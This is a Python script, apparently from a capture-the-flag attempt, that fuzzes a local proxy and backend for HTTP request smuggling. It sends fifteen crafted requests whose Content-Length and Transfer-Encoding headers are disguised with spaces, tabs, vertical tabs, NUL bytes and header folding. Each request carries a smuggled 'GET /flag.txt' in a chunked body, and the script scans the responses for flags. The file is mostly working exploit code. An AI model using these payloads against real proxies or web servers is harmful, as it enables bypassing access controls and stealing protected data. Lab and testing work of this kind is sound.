#!/usr/bin/env python3
from __future__ import annotations

import socket
import subprocess
import time
from pathlib import Path


ROOT = Path("/work")
SRC = ROOT / "solve" / "attempt-codex-02" / "src"
ATT = ROOT / "solve" / "attempt-codex-03"
OUT = ATT / "header_name_diff_outputs"
LOG = ATT / "header_name_differentials.log"


def recv_all(port: int, payload: bytes) -> bytes:
    data = bytearray()
    with socket.create_connection(("127.0.0.1", port), timeout=3) as s:
        s.settimeout(3)
        s.sendall(payload)
        try:
            while True:
                chunk = s.recv(65536)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
    return bytes(data)


def first(resp: bytes) -> str:
    return resp.split(b"\r\n", 1)[0].decode("latin1", "replace")


def make(headers: list[bytes], body: bytes = b"") -> bytes:
    base = [
        b"POST /api/status HTTP/1.1",
        b"Host: edge.local",
        b"Accept: application/json,*/*",
        b"Connection: close",
    ]
    return b"\r\n".join(base + headers) + b"\r\n\r\n" + body


def main() -> int:
    OUT.mkdir(exist_ok=True)
    proc = subprocess.Popen(["./deploy/run-local.sh"], cwd=SRC, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    try:
        time.sleep(2)
        smuggled = b"0\r\n\r\nGET /flag.txt HTTP/1.1\r\nHost: edge.local\r\nConnection: close\r\n\r\n"
        body = b"x=1"
        cases = [
            ("normal_cl", [b"Content-Length: 3"], body),
            ("cl_space_name", [b"Content-Length : 3"], body),
            ("cl_tab_name", [b"Content-Length\t: 3"], body),
            ("cl_vtab_name", [b"Content-Length\x0b: 3"], body),
            ("cl_nul_name", [b"Content-Length\x00: 3", b"Content-Length: 0"], body),
            ("cl_underscore", [b"Content_Length: 3", b"Content-Length: 0"], body),
            ("te_chunked", [b"Transfer-Encoding: chunked"], smuggled),
            ("te_space_name", [b"Transfer-Encoding : chunked", b"Content-Length: 0"], smuggled),
            ("te_tab_name", [b"Transfer-Encoding\t: chunked", b"Content-Length: 0"], smuggled),
            ("te_vtab_name", [b"Transfer-Encoding\x0b: chunked", b"Content-Length: 0"], smuggled),
            ("te_nul_name", [b"Transfer-Encoding\x00: chunked", b"Content-Length: 0"], smuggled),
            ("te_obs_fold", [b"Transfer-Encoding: identity", b" chunked", b"Content-Length: 0"], smuggled),
            ("conn_names_te", [b"Connection: Transfer-Encoding", b"Transfer-Encoding: chunked", b"Content-Length: 0"], smuggled),
            ("conn_names_cl", [b"Connection: Content-Length", b"Content-Length: 0"], smuggled),
            ("duplicate_cl_obfuscated", [b"Content-Length: 0", b"Content-Length\x0b: 64"], smuggled),
        ]
        lines: list[str] = []
        for idx, (name, headers, bdy) in enumerate(cases):
            payload = make(headers, bdy)
            try:
                proxy = recv_all(8080, payload)
            except Exception as e:
                proxy = f"ERROR proxy {type(e).__name__}: {e}".encode()
            try:
                direct = recv_all(15081, payload)
            except Exception as e:
                direct = f"ERROR direct {type(e).__name__}: {e}".encode()
            (OUT / f"{idx:02d}_{name}_proxy.bin").write_bytes(proxy)
            (OUT / f"{idx:02d}_{name}_direct.bin").write_bytes(direct)
            flaggy = any(x in proxy + direct for x in [b"R3CTF{", b"r3ctf{", b"FLAG", b"flag"])
            diff = first(proxy) != first(direct)
            lines.append(f"{idx:02d} {name} diff={diff} proxy={first(proxy)!r} direct={first(direct)!r} flaggy={flaggy} proxy_bytes={len(proxy)} direct_bytes={len(direct)}")
        LOG.write_text("\n".join(lines) + "\n")
        print(LOG.read_text())
        return 0
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()


if __name__ == "__main__":
    raise SystemExit(main())
